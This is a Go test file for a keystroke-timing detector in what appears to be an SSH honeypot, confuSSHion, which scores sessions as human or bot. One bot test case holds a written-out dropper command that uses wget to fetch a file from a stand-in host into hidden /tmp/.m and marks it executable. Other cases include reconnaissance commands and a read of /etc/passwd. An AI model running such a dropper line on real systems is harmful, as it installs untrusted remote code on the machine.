package humanoid

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestTrackerHumanTypingWithTypoFix(t *testing.T) {
	now := time.Date(2026, 12, 9, 10, 0, 0, 0, time.UTC)
	tr := NewTrackerWithClock(func() time.Time { return now })

	// Server sends MOTD + prompt.
	tr.RecordWrite([]byte("Oracle Corporation SunOS 5.11\r\nroot@sparky:~# "))

	// Human reads banner for 1.8s, then types "whami", hesitates 350ms,
	// hits backspace 3 times, then finishes "oami\r".
	now = now.Add(1800 * time.Millisecond)
	typeSeq := []struct {
		chunk []byte
		wait  time.Duration
	}{
		{[]byte("w"), 0},
		{[]byte("h"), 110 * time.Millisecond},
		{[]byte("a"), 95 * time.Millisecond},
		{[]byte("m"), 140 * time.Millisecond},
		{[]byte("i"), 85 * time.Millisecond},
		{[]byte{0x7f}, 380 * time.Millisecond}, // error-realization hesitation
		{[]byte{0x7f}, 90 * time.Millisecond},
		{[]byte{0x7f}, 85 * time.Millisecond},
		{[]byte("o"), 240 * time.Millisecond},
		{[]byte("a"), 95 * time.Millisecond},
		{[]byte("m"), 130 * time.Millisecond},
		{[]byte("i"), 90 * time.Millisecond},
		{[]byte("\r"), 180 * time.Millisecond},
	}
	for _, step := range typeSeq {
		now = now.Add(step.wait)
		tr.RecordRead(step.chunk)
		// Tiny echo writes should not reset read-think-type timer.
		tr.RecordWrite(step.chunk)
	}

	// Server sends command output + next prompt.
	tr.RecordWrite([]byte("root\r\nroot@sparky:~# "))
	now = now.Add(2400 * time.Millisecond)
	tr.RecordRead([]byte("\x1b[A")) // up arrow
	now = now.Add(520 * time.Millisecond)
	tr.RecordRead([]byte("\t")) // tab completion
	now = now.Add(300 * time.Millisecond)
	tr.RecordRead([]byte{0x03}) // Ctrl-C

	snap := tr.Snapshot()
	if snap == nil {
		t.Fatal("expected non-nil snapshot")
	}
	if snap.Backspaces != 3 {
		t.Errorf("Backspaces = %d, want 3", snap.Backspaces)
	}
	if snap.EditResumes != 1 {
		t.Errorf("EditResumes = %d, want 1", snap.EditResumes)
	}
	if snap.BackspaceHesitations != 1 {
		t.Errorf("BackspaceHesitations = %d, want 1", snap.BackspaceHesitations)
	}
	if snap.ArrowKeys != 1 {
		t.Errorf("ArrowKeys = %d, want 1", snap.ArrowKeys)
	}
	if snap.TabKeys != 1 {
		t.Errorf("TabKeys = %d, want 1", snap.TabKeys)
	}
	if snap.ControlKeys != 1 {
		t.Errorf("ControlKeys = %d, want 1", snap.ControlKeys)
	}
	if snap.ThinkSamples != 2 || snap.MedianThinkMS < 1500 {
		t.Errorf("ThinkSamples=%d MedianThinkMS=%d, want 2 and >=1500ms", snap.ThinkSamples, snap.MedianThinkMS)
	}
	if snap.BurstPauses < 1 {
		t.Errorf("BurstPauses = %d, want >= 1", snap.BurstPauses)
	}
	if snap.CVMilli < 220 {
		t.Errorf("CVMilli = %d, want >= 220 for natural cadence", snap.CVMilli)
	}

	res := Evaluate(&ingest.SessionBundle{
		AuthMethod:    "password",
		ClientVersion: "SSH-2.0-OpenSSH_9.9",
		Keystrokes:    snap,
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "whoami", Output: "root\n"},
		},
	})
	if !res.IsHumanoid {
		t.Fatalf("expected humanoid=true, got score=%d signals=%v", res.Score, res.Signals)
	}
	if res.Score < 75 {
		t.Errorf("expected strong humanoid score >=75, got %d (%v)", res.Score, res.Signals)
	}
}

func TestTrackerAndEvaluateRejectBots(t *testing.T) {
	now := time.Date(2026, 12, 9, 10, 0, 0, 0, time.UTC)

	t.Run("burst script bot", func(t *testing.T) {
		tr := NewTrackerWithClock(func() time.Time { return now })
		tr.RecordWrite([]byte("Welcome to Solaris\r\n# "))
		now = now.Add(20 * time.Millisecond)
		tr.RecordRead([]byte("uname -a; lscpu; wget http://bad.invalid/m -O /tmp/.m && chmod +x /tmp/.m\n"))
		res := Evaluate(&ingest.SessionBundle{
			AuthMethod:    "password",
			ClientVersion: "SSH-2.0-libssh2_1.8.0",
			Keystrokes:    tr.Snapshot(),
			Events: []ingest.Event{
				{TS: now, Kind: "cmd", Input: "uname -a; lscpu; wget http://bad.invalid/m -O /tmp/.m && chmod +x /tmp/.m"},
			},
		})
		if res.IsHumanoid || res.Score != 0 {
			t.Fatalf("burst bot flagged: score=%d humanoid=%v signals=%v", res.Score, res.IsHumanoid, res.Signals)
		}
	})

	t.Run("metronomic fake-typing bot", func(t *testing.T) {
		tr := NewTrackerWithClock(func() time.Time { return now })
		cmd := "uname -a && cat /proc/cpuinfo\r"
		for i := range len(cmd) {
			now = now.Add(80 * time.Millisecond) // exact 80ms sleep per char
			tr.RecordRead([]byte{cmd[i]})
		}
		res := Evaluate(&ingest.SessionBundle{
			AuthMethod:    "password",
			ClientVersion: "SSH-2.0-paramiko_3.4.0",
			Keystrokes:    tr.Snapshot(),
			Events:        []ingest.Event{{TS: now, Kind: "cmd", Input: "uname -a && cat /proc/cpuinfo"}},
		})
		if res.IsHumanoid {
			t.Fatalf("metronome bot flagged as humanoid: score=%d signals=%v", res.Score, res.Signals)
		}
	})

	t.Run("non-interactive exec command", func(t *testing.T) {
		res := Evaluate(&ingest.SessionBundle{
			AuthMethod:    "password",
			LoginCommand:  "uname -a",
			ClientVersion: "SSH-2.0-OpenSSH_9.9",
			Events:        []ingest.Event{{TS: now, Kind: "cmd", Input: "uname -a"}},
		})
		if res.IsHumanoid || res.Score != 0 {
			t.Fatalf("exec session flagged: score=%d", res.Score)
		}
	})

	t.Run("non-terminal HTTP session", func(t *testing.T) {
		res := Evaluate(&ingest.SessionBundle{
			AuthMethod: "http/form",
			Events:     []ingest.Event{{TS: now, Kind: "http", Input: "GET /admin"}},
		})
		if res.IsHumanoid || res.Score != 0 {
			t.Fatalf("http session flagged: score=%d", res.Score)
		}
	})

	t.Run("polite slow bot without idiosyncrasies", func(t *testing.T) {
		res := Evaluate(&ingest.SessionBundle{
			AuthMethod:    "password",
			ClientVersion: "SSH-2.0-OpenSSH_9.9",
			SSHRequests:   []ingest.SSHRequest{{Type: "pty-req", Value: "term=xterm-256color width=140 height=42"}},
			Events: []ingest.Event{
				{TS: now, Kind: "cmd", Input: "uname -a", Output: "Linux box 6.1\n"},
				{TS: now.Add(3 * time.Second), Kind: "cmd", Input: "id", Output: "uid=0(root)\n"},
				{TS: now.Add(11 * time.Second), Kind: "cmd", Input: "w", Output: "root pts/0\n"},
			},
		})
		if res.IsHumanoid {
			t.Fatalf("polite slow bot without idiosyncrasies should stay below threshold: score=%d signals=%v", res.Score, res.Signals)
		}
	})
}

func TestEvaluateHistoricalBehavioralForensics(t *testing.T) {
	now := time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC)
	res := Evaluate(&ingest.SessionBundle{
		AuthMethod:    "password",
		ClientVersion: "SSH-2.0-OpenSSH_9.8",
		SSHRequests: []ingest.SSHRequest{
			{TS: now, Type: "pty-req", Value: "term=xterm-256color width=152 height=44"},
			{TS: now.Add(5 * time.Second), Type: "window-change", Value: "width=168 height=48 pixel_width=0 pixel_height=0"},
		},
		Events: []ingest.Event{
			{TS: now, Kind: "login", Output: "Welcome\n"},
			{TS: now.Add(3 * time.Second), Kind: "cmd", Input: "sl", Output: "-bash: sl: command not found\n", ExitCode: 127},
			{TS: now.Add(5 * time.Second), Kind: "cmd", Input: "ls", Output: "notes_2026.txt  payroll_archive\n", ExitCode: 0},
			{TS: now.Add(12 * time.Second), Kind: "cmd", Input: "cat notes_2026.txt", Output: "todo: rotate keys\n", ExitCode: 0},
		},
	})
	if !res.IsHumanoid {
		t.Fatalf("expected historical human session to be flagged, got score=%d signals=%v", res.Score, res.Signals)
	}
	if res.TypoRepairs != 1 {
		t.Errorf("TypoRepairs = %d, want 1", res.TypoRepairs)
	}
	if res.OutputFollows != 1 {
		t.Errorf("OutputFollows = %d, want 1", res.OutputFollows)
	}
	if !slices.Contains(res.Signals, "terminal resized") {
		t.Errorf("missing terminal resized signal in %v", res.Signals)
	}
	if !strings.Contains(res.Summary, "sl → ls") {
		t.Errorf("summary %q missing typo repair pair", res.Summary)
	}
}

func TestIsTypoRepairPair(t *testing.T) {
	cases := []struct {
		prev string
		next string
		want bool
	}{
		{"sl", "ls", true},
		{"unmae -a", "uname -a", true},
		{"whoam", "whoami", true},
		{"cat /etc/paswd", "cat /etc/passwd", true},
		{"cd /et", "cd /etc", true},
		{"id", "ls", false},
		{"ls", "cd", false},
		{"uname -a", "uname -a", false},
		{"uname -a; id", "uname -a; ls", false},
	}
	for _, tc := range cases {
		if got := isTypoRepairPair(tc.prev, tc.next); got != tc.want {
			t.Errorf("isTypoRepairPair(%q, %q) = %v, want %v", tc.prev, tc.next, got, tc.want)
		}
	}
}
